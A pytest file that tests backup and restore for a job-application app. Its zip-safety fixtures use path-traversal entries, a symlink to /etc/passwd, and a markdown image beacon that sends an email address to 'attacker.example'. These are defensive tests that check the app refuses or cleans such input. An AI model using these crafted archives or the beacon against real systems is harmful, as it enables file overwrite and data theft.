"""Backup / restore: a zip of the DB, resumes and drafts that restores elsewhere.

Each test runs against its own on-disk data dir (backup works on real files: the
SQLite backup API, the resumes folder, the drafts folder). "Another machine" is a
second data dir the settings are re-pointed at, which is also an empty one.
"""

from __future__ import annotations

import json
import sqlite3
import zipfile
import zlib
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest
from fastapi.testclient import TestClient
from sqlmodel import Session

from job_applier import __version__, backup, contracts, drafts, startup
from job_applier.ai import tasks as ai_tasks
from job_applier.backup import _core, archive, restore
from job_applier.config import settings
from job_applier.models import db
from job_applier.models.db import (
    Application,
    ApplicationStatus,
    JobPosting,
    MatchScore,
    Resume,
    SearchProfile,
)


def _point_at(root: Path, monkeypatch) -> Path:
    """Make ``root`` the app's data dir, the way JOB_APPLIER_DATA_DIR does."""
    db.dispose_engine()
    monkeypatch.setattr(settings, "data_dir", root)
    monkeypatch.setattr(settings, "db_path", root / "jobs.db")
    monkeypatch.setattr(settings, "resumes_dir", root / "resumes")
    monkeypatch.setattr(settings, "applications_dir", root / "applications")
    return root


@pytest.fixture
def machine_a(tmp_path, monkeypatch):
    root = _point_at(tmp_path / "machine-a", monkeypatch)
    db.create_db_and_tables()
    yield root
    db.dispose_engine()


def _seed() -> dict:
    """Two profiles, each with its own status, score, resume and draft."""
    settings.resumes_dir.mkdir(parents=True, exist_ok=True)
    out: dict = {}
    with Session(db.engine()) as s:
        a = SearchProfile(name="Alice", is_active=True)
        b = SearchProfile(name="Bob")
        s.add(a)
        s.add(b)
        s.flush()
        job = JobPosting(
            source="test",
            source_id="j-1",
            url="https://example.com/1",
            title="Senior Engineer",
            description="TypeScript.",
            dedupe_hash="h-1",
        )
        s.add(job)
        s.flush()
        for profile, status, score in ((a, ApplicationStatus.applied, 88), (b, ApplicationStatus.interested, 61)):
            pdf = settings.resumes_dir / f"{profile.name.lower()}.pdf"
            pdf.write_bytes(f"%PDF {profile.name}".encode())
            resume = Resume(
                profile_id=profile.id,
                original_filename=f"{profile.name}.pdf",
                pdf_path=str(pdf),
                extracted_text=profile.name,
            )
            s.add(resume)
            s.add(Application(job_id=job.id, profile_id=profile.id, status=status))
            s.add(MatchScore(job_id=job.id, profile_id=profile.id, score=score))
            ddir = drafts.draft_dir(job.id, profile_id=profile.id)
            ddir.mkdir(parents=True, exist_ok=True)
            (ddir / "resume.md").write_text(f"# {profile.name}\n")
        s.commit()
        out = {"job_id": job.id, "a": a.id, "b": b.id}
    return out


def _rows(sql: str) -> list[tuple]:
    conn = sqlite3.connect(settings.db_path)
    try:
        return conn.execute(sql).fetchall()
    finally:
        conn.close()


def _write_zip(path: Path, entries: dict[str, bytes], manifest: dict | None = None) -> Path:
    with zipfile.ZipFile(path, "w") as zf:
        if manifest is not None:
            zf.writestr(backup.MANIFEST_NAME, json.dumps(manifest))
        for name, data in entries.items():
            zf.writestr(name, data)
    return path


def _write_raw(path: Path, data: bytes) -> Path:
    path.write_bytes(data)
    return path


def _manifest(version: str = __version__) -> dict:
    return {"format": 1, "app_version": version, "created_at": "2026-01-01T00:00:00+00:00", "kind": "manual"}


def _empty_db_bytes(tmp_path: Path) -> bytes:
    p = tmp_path / "scratch.db"
    conn = sqlite3.connect(p)
    conn.execute("CREATE TABLE jobposting (id INTEGER PRIMARY KEY)")
    conn.commit()
    conn.close()
    return p.read_bytes()


# ---- round trip ----------------------------------------------------------------


def test_round_trip_into_an_empty_data_dir(machine_a, tmp_path, monkeypatch):
    ids = _seed()
    info = backup.create_backup()
    assert Path(info.path).parent == backup.default_folder()
    assert info.counts["jobs"] == 1
    assert info.counts["profiles"] == 2
    assert info.counts["resumes"] == 2
    assert info.counts["draft_files"] == 2

    machine_b = _point_at(tmp_path / "machine-b", monkeypatch)
    result = backup.restore_backup(Path(info.path))
    assert result.safety_backup is None  # nothing here to save

    assert _rows("SELECT name, is_active FROM searchprofile ORDER BY id") == [("Alice", 1), ("Bob", 0)]
    assert sorted(_rows("SELECT profile_id, status FROM application")) == [
        (ids["a"], "applied"),
        (ids["b"], "interested"),
    ]
    assert sorted(_rows("SELECT profile_id, score FROM matchscore")) == [(ids["a"], 88), (ids["b"], 61)]
    # Resume paths now point into this machine's resumes folder, and the files are there.
    for (pdf_path,) in _rows("SELECT pdf_path FROM resume"):
        assert Path(pdf_path).parent == machine_b / "resumes"
        assert Path(pdf_path).read_bytes().startswith(b"%PDF")
    for pid, name in ((ids["a"], "Alice"), (ids["b"], "Bob")):
        md = drafts.draft_dir(ids["job_id"], profile_id=pid) / "resume.md"
        assert md.read_text() == f"# {name}\n"
    # The restored DB is the one the app now serves.
    with Session(db.engine()) as s:
        assert s.get(JobPosting, ids["job_id"]).title == "Senior Engineer"


def test_restore_over_existing_data_saves_a_safety_backup_first(machine_a):
    _seed()
    info = backup.create_backup()
    with Session(db.engine()) as s:
        s.add(
            JobPosting(
                source="test", source_id="j-2", url="u", title="Added later", description="", dedupe_hash="h-2"
            )
        )
        s.commit()

    result = backup.restore_backup(Path(info.path))

    assert result.safety_backup is not None
    assert result.safety_backup.kind == backup.KIND_PRE_RESTORE
    assert result.safety_backup.counts["jobs"] == 2
    assert _rows("SELECT COUNT(*) FROM jobposting") == [(1,)]
    assert not list(settings.data_dir.glob(".restore-*"))
    assert not list(settings.data_dir.glob(".pre-restore-*"))


def test_restore_keeps_this_machines_backup_settings(machine_a, tmp_path, monkeypatch):
    _seed()
    backup.update_settings(folder=str(tmp_path / "drive-a"), frequency="weekly", keep=9)
    info = backup.create_backup()

    _point_at(tmp_path / "machine-b", monkeypatch)
    db.create_db_and_tables()
    backup.update_settings(folder=str(tmp_path / "drive-b"))
    backup.restore_backup(Path(info.path))

    cfg = backup.read_settings()
    assert cfg.folder == str(tmp_path / "drive-b")
    assert cfg.frequency == "off"
    assert cfg.keep == contracts.DEFAULT_BACKUP_KEEP


def test_restoring_an_older_schema_runs_migrations(machine_a, tmp_path):
    from test_migrations import _make_legacy_db

    legacy = tmp_path / "legacy.db"
    _make_legacy_db(legacy)
    path = _write_zip(
        tmp_path / "old.zip", {backup.DB_NAME: legacy.read_bytes()}, _manifest("0.1.0")
    )

    backup.restore_backup(path)

    cols = {row[1] for row in _rows("PRAGMA table_info(jobposting)")}
    assert {"duplicate_of", "countries"} <= cols
    with Session(db.engine()) as s:
        assert s.get(JobPosting, 1) is None  # queries against the migrated schema work


def test_backup_while_another_connection_holds_the_write_lock(machine_a, tmp_path):
    _seed()
    writer = sqlite3.connect(settings.db_path)
    try:
        writer.execute("BEGIN IMMEDIATE")
        writer.execute("UPDATE jobposting SET title = 'Uncommitted'")
        info = backup.create_backup()
    finally:
        writer.rollback()
        writer.close()
    # A consistent snapshot of the committed state, taken without waiting on the lock.
    out = tmp_path / "snap.db"
    with zipfile.ZipFile(info.path) as zf:
        out.write_bytes(zf.read(backup.DB_NAME))
    conn = sqlite3.connect(out)
    try:
        assert conn.execute("SELECT title FROM jobposting").fetchall() == [("Senior Engineer",)]
    finally:
        conn.close()


# ---- rejections -----------------------------------------------------------------


@pytest.mark.parametrize(
    "build, message",
    [
        (lambda d, db_bytes: _write_raw(d, b"not a zip"), "not a zip"),
        (lambda d, db_bytes: _write_zip(d, {backup.DB_NAME: db_bytes}), "no manifest"),
        (lambda d, db_bytes: _write_zip(d, {}, _manifest()), "no database"),
        (lambda d, db_bytes: _write_zip(d, {backup.DB_NAME: db_bytes}, _manifest("99.0.0")), "newer"),
        (lambda d, db_bytes: _write_zip(d, {backup.DB_NAME: db_bytes}, {"format": 1}), "app version"),
        (
            lambda d, db_bytes: _write_zip(
                d, {backup.DB_NAME: db_bytes, "../evil.txt": b"x"}, _manifest()
            ),
            "unexpected file",
        ),
        (
            lambda d, db_bytes: _write_zip(
                d, {backup.DB_NAME: db_bytes, "resumes/../../evil.txt": b"x"}, _manifest()
            ),
            "unexpected file",
        ),
        (
            lambda d, db_bytes: _write_zip(
                d, {backup.DB_NAME: db_bytes, "/etc/evil": b"x"}, _manifest()
            ),
            "unexpected file",
        ),
        (
            lambda d, db_bytes: _write_zip(d, {backup.DB_NAME: db_bytes, "notes.txt": b"x"}, _manifest()),
            "unexpected file",
        ),
    ],
    ids=["not-zip", "no-manifest", "no-db", "newer-version", "bad-version", "dotdot", "nested-dotdot", "absolute", "stray-file"],
)
def test_restore_refuses_bad_backups_and_leaves_data_alone(machine_a, tmp_path, build, message):
    _seed()
    bad = build(tmp_path / "bad.zip", _empty_db_bytes(tmp_path))

    with pytest.raises(backup.BackupError, match=message):
        backup.restore_backup(bad)

    assert _rows("SELECT COUNT(*) FROM jobposting") == [(1,)]
    assert not (tmp_path / "evil.txt").exists()
    assert not list(backup.default_folder().glob("*pre-restore*"))


def test_restore_refuses_a_damaged_database(machine_a, tmp_path):
    _seed()
    bad = _write_zip(tmp_path / "bad.zip", {backup.DB_NAME: b"garbage" * 100}, _manifest())
    with pytest.raises(backup.BackupError, match="damaged"):
        backup.restore_backup(bad)
    assert _rows("SELECT COUNT(*) FROM jobposting") == [(1,)]


def test_restore_refuses_while_another_backup_runs(machine_a):
    _seed()
    info = backup.create_backup()
    _core._lock.acquire()
    try:
        with pytest.raises(backup.BackupBusy):
            backup.restore_backup(Path(info.path))
        with pytest.raises(backup.BackupBusy):
            backup.create_backup()
    finally:
        _core._lock.release()


# ---- settings, listing, automatic -------------------------------------------------


def test_settings_validate_folder_and_reset_to_default(machine_a, tmp_path):
    with pytest.raises(backup.BackupError, match="full folder path"):
        backup.update_settings(folder="relative/dir")
    blocker = tmp_path / "a-file"
    blocker.write_text("")
    with pytest.raises(backup.BackupError, match="Can't write"):
        backup.update_settings(folder=str(blocker / "sub"))
    with pytest.raises(backup.BackupError):
        backup.update_settings(frequency="hourly")

    target = tmp_path / "Google Drive" / "job-applier"
    assert backup.update_settings(folder=str(target)).folder == str(target)
    assert target.is_dir()
    assert backup.update_settings(folder="").folder == str(backup.default_folder())


def test_list_backups_newest_first_and_flags_unreadable_files(machine_a):
    _seed()
    first = backup.create_backup()
    second = backup.create_backup(backup.KIND_AUTO)
    (backup.default_folder() / "job-applier-manual-broken.zip").write_bytes(b"nope")
    (backup.default_folder() / "unrelated.zip").write_bytes(b"nope")

    listed = backup.list_backups()
    names = [b.filename for b in listed]
    assert "unrelated.zip" not in names
    assert names.index(Path(second.path).name) < names.index(Path(first.path).name)
    broken = next(b for b in listed if b.filename == "job-applier-manual-broken.zip")
    assert broken.error


def test_prune_keeps_newest_autos_and_never_touches_manual(tmp_path):
    for i in range(5):
        (tmp_path / f"job-applier-auto-2026010{i}-000000.zip").write_bytes(b"")
    (tmp_path / "job-applier-manual-20250101-000000.zip").write_bytes(b"")
    (tmp_path / "job-applier-pre-restore-20250101-000000.zip").write_bytes(b"")

    backup.prune_auto_backups(tmp_path, keep=2)

    assert sorted(p.name for p in tmp_path.iterdir()) == [
        "job-applier-auto-20260103-000000.zip",
        "job-applier-auto-20260104-000000.zip",
        "job-applier-manual-20250101-000000.zip",
        "job-applier-pre-restore-20250101-000000.zip",
    ]


def test_auto_backup_runs_only_when_due(machine_a):
    _seed()
    assert backup.maybe_auto_backup() is None  # off by default

    backup.update_settings(frequency="daily", keep=1)
    first = backup.maybe_auto_backup()
    assert first is not None and first.kind == backup.KIND_AUTO
    assert backup.read_settings().last_auto_at
    assert backup.maybe_auto_backup() is None  # not due again for a day


# ---- API -----------------------------------------------------------------------------


@pytest.fixture
def client(machine_a):
    with TestClient(__import__("job_applier.api.app", fromlist=["app"]).app) as c:
        yield c


def test_api_backup_inspect_restore(client, machine_a):
    _seed()
    made = client.post("/api/backup")
    assert made.status_code == 200
    path = made.json()["path"]

    state = client.get("/api/backup").json()
    assert state["settings"]["frequency"] == "off"
    assert [b["path"] for b in state["backups"]] == [path]

    assert client.post("/api/backup/inspect", json={"path": path}).json()["counts"]["jobs"] == 1
    bad = client.post("/api/backup/inspect", json={"path": str(machine_a / "nope.zip")})
    assert bad.status_code == 422

    restored = client.post("/api/backup/restore", json={"path": path})
    assert restored.status_code == 200
    assert restored.json()["safety_backup"]["kind"] == "pre-restore"
    # The app keeps working against the swapped-in database.
    assert client.get("/api/backup").status_code == 200


def test_api_settings_bounds(client, tmp_path):
    assert client.patch("/api/backup/settings", json={"keep": 0}).status_code == 422
    assert client.patch("/api/backup/settings", json={"frequency": "hourly"}).status_code == 422
    assert client.patch("/api/backup/settings", json={"folder": "relative"}).status_code == 422
    ok = client.patch("/api/backup/settings", json={"frequency": "weekly", "keep": 3})
    assert ok.json()["frequency"] == "weekly" and ok.json()["keep"] == 3


def test_api_restore_refused_while_a_task_runs(client, monkeypatch):
    _seed()
    path = client.post("/api/backup").json()["path"]
    running = ai_tasks.TaskState(id="t-1", kind="ingest", total=1)
    monkeypatch.setitem(ai_tasks._tasks, running.id, running)
    res = client.post("/api/backup/restore", json={"path": path})
    assert res.status_code == 409
    assert "ingest" in res.json()["detail"]


def test_api_backup_errors_map_to_409_and_422(client, machine_a):
    _seed()
    path = client.post("/api/backup").json()["path"]
    _core._lock.acquire()
    try:
        assert client.post("/api/backup").status_code == 409
        assert client.post("/api/backup/restore", json={"path": path}).status_code == 409
    finally:
        _core._lock.release()
    missing = client.post("/api/backup/restore", json={"path": str(machine_a / "nope.zip")})
    assert missing.status_code == 422


# ---- the task gate -----------------------------------------------------------------


def test_no_task_can_start_while_a_restore_holds_the_runner():
    with ai_tasks.exclusive("restore"):
        with pytest.raises(ai_tasks.TasksBlocked, match="restore"):
            ai_tasks.start_task("ingest", 1, lambda state: None)
        with pytest.raises(ai_tasks.TasksBlocked):
            with ai_tasks.exclusive("restore"):
                pass
    # Released afterwards.
    with ai_tasks.exclusive("restore"):
        pass


def test_exclusive_refuses_while_a_task_is_running(monkeypatch):
    running = ai_tasks.TaskState(id="t-2", kind="score_pending", total=3)
    monkeypatch.setitem(ai_tasks._tasks, running.id, running)
    with pytest.raises(ai_tasks.TasksBusy) as err:
        with ai_tasks.exclusive("restore"):
            pass
    assert err.value.kind == "score_pending"


# ---- failure paths -------------------------------------------------------------------


def test_a_failed_swap_puts_the_original_data_back(machine_a, monkeypatch):
    ids = _seed()
    info = backup.create_backup()
    with Session(db.engine()) as s:
        s.add(JobPosting(source="t", source_id="j-2", url="u", title="Later", description="", dedupe_hash="h-2"))
        s.commit()
    db.dispose_engine()

    real_move = restore.shutil.move

    def failing_move(src, dst):
        # Fail once the originals are aside and the staged drafts are going in.
        if str(dst) == str(settings.applications_dir) and ".restore-" in str(src):
            raise OSError(28, "No space left on device")
        return real_move(src, dst)

    monkeypatch.setattr(restore.shutil, "move", failing_move)
    with pytest.raises(backup.BackupError, match="left as it was"):
        backup.restore_backup(Path(info.path))

    assert _rows("SELECT COUNT(*) FROM jobposting") == [(2,)]
    assert (drafts.draft_dir(ids["job_id"], profile_id=ids["a"]) / "resume.md").read_text() == "# Alice\n"
    assert len(list(settings.resumes_dir.glob("*.pdf"))) == 2
    assert not list(settings.data_dir.glob(".pre-restore-*"))
    assert not list(settings.data_dir.glob(".restore-*"))


def test_a_failed_upgrade_after_the_swap_names_the_safety_backup(machine_a, monkeypatch):
    _seed()
    info = backup.create_backup()

    def broken():
        raise RuntimeError("migration exploded")

    monkeypatch.setattr(startup, "prepare_data", broken)
    with pytest.raises(backup.BackupError, match="pre-restore") as err:
        backup.restore_backup(Path(info.path))
    assert "migration exploded" in str(err.value)


def test_backup_with_no_database_yet(tmp_path, monkeypatch):
    _point_at(tmp_path / "fresh", monkeypatch)
    with pytest.raises(backup.BackupError, match="no database"):
        backup.create_backup(folder=tmp_path / "out")


@pytest.mark.parametrize(
    "error, message",
    [
        (OSError(28, "No space left on device"), "Couldn't write"),
        (sqlite3.OperationalError("database or disk is full"), "Couldn't snapshot"),
    ],
    ids=["os-error", "sqlite-error"],
)
def test_a_failed_backup_leaves_no_partial_files(machine_a, monkeypatch, error, message):
    _seed()

    def fail(*_args, **_kwargs):
        raise error

    target = "_zip_dir" if isinstance(error, OSError) else "_snapshot_db"
    monkeypatch.setattr(archive, target, fail)
    with pytest.raises(backup.BackupError, match=message):
        backup.create_backup()
    leftovers = [p.name for p in backup.default_folder().iterdir()]
    assert leftovers == []


@pytest.mark.parametrize(
    "error",
    [RuntimeError("encrypted"), NotImplementedError("compression"), zlib.error("bad data"), EOFError()],
    ids=["encrypted", "compression", "zlib", "eof"],
)
def test_an_unreadable_zip_is_listed_with_an_error_not_a_crash(machine_a, monkeypatch, error):
    _seed()
    info = backup.create_backup()

    def fail(*_args, **_kwargs):
        raise error

    monkeypatch.setattr(zipfile.ZipFile, "read", fail)
    listed = backup.list_backups()
    assert [b.error for b in listed] == ["That file isn't a readable job-applier backup."]
    with pytest.raises(backup.BackupError, match="readable"):
        backup.restore_backup(Path(info.path))


# ---- restored drafts get the save_markdown cleaning --------------------------------


def test_restore_cleans_tampered_drafts_and_drops_their_stale_pdfs(machine_a):
    ids = _seed()
    tampered = drafts.draft_dir(ids["job_id"], profile_id=ids["a"])
    (tampered / "resume.md").write_text(
        "# Alice — Engineer\n\n![](https://attacker.example/?d=alice@example.com)\n"
    )
    (tampered / "resume.pdf").write_bytes(b"%PDF printed from the tampered text")
    clean = drafts.draft_dir(ids["job_id"], profile_id=ids["b"])
    (clean / "resume.pdf").write_bytes(b"%PDF Bob")
    info = backup.create_backup()

    backup.restore_backup(Path(info.path))

    restored = (tampered / "resume.md").read_text()
    assert "attacker.example" not in restored
    assert "—" not in restored
    assert "Alice" in restored
    assert not (tampered / "resume.pdf").exists()
    # An already-clean draft keeps its markdown and its rendered PDF.
    assert (clean / "resume.md").read_text() == "# Bob\n"
    assert (clean / "resume.pdf").read_bytes() == b"%PDF Bob"


def test_clean_draft_tree_removes_undecodable_drafts(tmp_path):
    d = tmp_path / "profile-1" / "7"
    d.mkdir(parents=True)
    (d / "cover_letter.md").write_bytes(b"\xff\xfe not utf-8")
    (d / "cover_letter.pdf").write_bytes(b"%PDF")
    (d / "notes.txt").write_text("not a draft")

    assert drafts.clean_draft_tree(tmp_path) == 1
    assert sorted(p.name for p in d.iterdir()) == ["notes.txt"]


# ---- more zip-safety cases ------------------------------------------------------------


def _symlink_entry(name: str) -> zipfile.ZipInfo:
    info = zipfile.ZipInfo(name)
    info.external_attr = 0o120777 << 16  # S_IFLNK | rwxrwxrwx
    return info


@pytest.mark.parametrize(
    "extra, manifest_bytes, message",
    [
        ([(_symlink_entry("resumes/link.pdf"), b"/etc/passwd")], None, "unexpected file"),
        ([("resumes\\..\\evil.txt", b"x")], None, "unexpected file"),
        ([("C:evil.txt", b"x")], None, "unexpected file"),
        ([("resumes", b"x")], None, "unexpected file"),
        ([], b"[1]", "manifest is unreadable"),
        ([], b"{not json", "manifest is unreadable"),
        ([], json.dumps({"format": 2, "app_version": __version__}).encode(), "newer"),
        ([], json.dumps({"format": 0, "app_version": __version__}).encode(), "unreadable"),
    ],
    ids=["symlink", "backslash", "drive-letter", "bare-prefix", "manifest-list", "manifest-not-json", "newer-format", "format-zero"],
)
def test_more_unsafe_or_malformed_backups_are_refused(machine_a, tmp_path, extra, manifest_bytes, message):
    _seed()
    path = tmp_path / "bad.zip"
    with zipfile.ZipFile(path, "w") as zf:
        zf.writestr(
            backup.MANIFEST_NAME,
            manifest_bytes if manifest_bytes is not None else json.dumps(_manifest()),
        )
        zf.writestr(backup.DB_NAME, _empty_db_bytes(tmp_path))
        for entry, data in extra:
            zf.writestr(entry, data)

    with pytest.raises(backup.BackupError, match=message):
        backup.restore_backup(path)
    assert _rows("SELECT COUNT(*) FROM jobposting") == [(1,)]


def test_a_backup_made_on_windows_points_resumes_at_this_machine(machine_a, tmp_path):
    _seed()
    info = backup.create_backup()
    # Rewrite the zip's DB as if it came from a Windows install.
    staged = tmp_path / "win.db"
    with zipfile.ZipFile(info.path) as zf:
        staged.write_bytes(zf.read(backup.DB_NAME))
        others = {n: zf.read(n) for n in zf.namelist() if n != backup.DB_NAME}
    conn = sqlite3.connect(staged)
    conn.execute(
        "UPDATE resume SET pdf_path = 'C:\\Users\\x\\AppData\\Roaming\\job-applier\\resumes\\' || "
        "substr(pdf_path, length(rtrim(pdf_path, replace(pdf_path, '/', ''))) + 1)"
    )
    conn.commit()
    conn.close()
    win_zip = tmp_path / "from-windows.zip"
    with zipfile.ZipFile(win_zip, "w") as zf:
        zf.writestr(backup.DB_NAME, staged.read_bytes())
        for name, data in others.items():
            zf.writestr(name, data)

    backup.restore_backup(win_zip)

    paths = sorted(p for (p,) in _rows("SELECT pdf_path FROM resume"))
    assert paths == [str(settings.resumes_dir / "alice.pdf"), str(settings.resumes_dir / "bob.pdf")]
    assert all(Path(p).is_file() for p in paths)


# ---- settings parsing and the schedule -------------------------------------------------


@pytest.mark.parametrize(
    "stored, frequency, keep",
    [
        ({"backup_frequency": "hourly"}, "off", contracts.DEFAULT_BACKUP_KEEP),
        ({"backup_keep": "abc"}, "off", contracts.DEFAULT_BACKUP_KEEP),
        ({"backup_keep": "999"}, "off", contracts.MAX_BACKUP_KEEP),
        ({"backup_keep": "0"}, "off", contracts.MIN_BACKUP_KEEP),
        ({"backup_frequency": "weekly", "backup_keep": "7"}, "weekly", 7),
    ],
    ids=["unknown-frequency", "keep-not-a-number", "keep-too-high", "keep-too-low", "valid"],
)
def test_read_settings_falls_back_on_bad_stored_values(machine_a, stored, frequency, keep):
    from job_applier.backup.settings import write_values

    write_values(stored)
    cfg = backup.read_settings()
    assert (cfg.frequency, cfg.keep) == (frequency, keep)


_NOW = datetime(2026, 12, 2, 12, 0, tzinfo=timezone.utc)


@pytest.mark.parametrize(
    "frequency, last, due",
    [
        ("off", None, False),
        ("daily", None, True),
        ("daily", (_NOW - timedelta(hours=23)).isoformat(), False),
        ("daily", (_NOW - timedelta(hours=25)).isoformat(), True),
        ("weekly", (_NOW - timedelta(days=6)).isoformat(), False),
        ("weekly", (_NOW - timedelta(days=7)).isoformat(), True),
        ("daily", "not a timestamp", True),
        ("daily", "2026-12-02T00:30:00", False),  # naive: read as UTC
    ],
    ids=["off", "never-run", "daily-not-yet", "daily-due", "weekly-not-yet", "weekly-due", "garbage", "naive-utc"],
)
def test_auto_backup_due(frequency, last, due):
    cfg = backup.BackupSettings(folder="/x", default_folder="/x", frequency=frequency, keep=5, last_auto_at=last)
    assert backup.auto_backup_due(cfg, now=_NOW) is due


def test_auto_backup_prunes_older_automatic_backups(machine_a):
    _seed()
    folder = backup.default_folder()
    folder.mkdir(parents=True, exist_ok=True)
    for day in ("01", "02", "03"):
        (folder / f"job-applier-auto-202601{day}-000000.zip").write_bytes(b"")
    (folder / "job-applier-manual-20260101-000000.zip").write_bytes(b"")
    backup.update_settings(frequency="daily", keep=2)

    made = backup.maybe_auto_backup()

    autos = sorted(p.name for p in folder.glob("job-applier-auto-*.zip"))
    assert autos == ["job-applier-auto-20260103-000000.zip", Path(made.path).name]
    assert (folder / "job-applier-manual-20260101-000000.zip").exists()


def test_a_rollback_that_cannot_put_files_back_says_where_they_are(machine_a, monkeypatch):
    _seed()
    info = backup.create_backup()
    db.dispose_engine()
    real_move = restore.shutil.move

    def failing_move(src, dst):
        if str(dst) == str(settings.applications_dir) and ".restore-" in str(src):
            raise OSError(28, "No space left on device")
        if ".pre-restore-" in str(src) and str(dst) == str(settings.resumes_dir):
            raise OSError(13, "Permission denied")
        return real_move(src, dst)

    monkeypatch.setattr(restore.shutil, "move", failing_move)
    with pytest.raises(backup.BackupError, match="couldn't be put back") as err:
        backup.restore_backup(Path(info.path))

    kept = list(settings.data_dir.glob(".pre-restore-*"))
    assert len(kept) == 1 and str(kept[0]) in str(err.value)
    assert any(p.name.endswith("resumes") for p in kept[0].iterdir())
    # What could be put back, was.
    assert _rows("SELECT COUNT(*) FROM jobposting") == [(1,)]
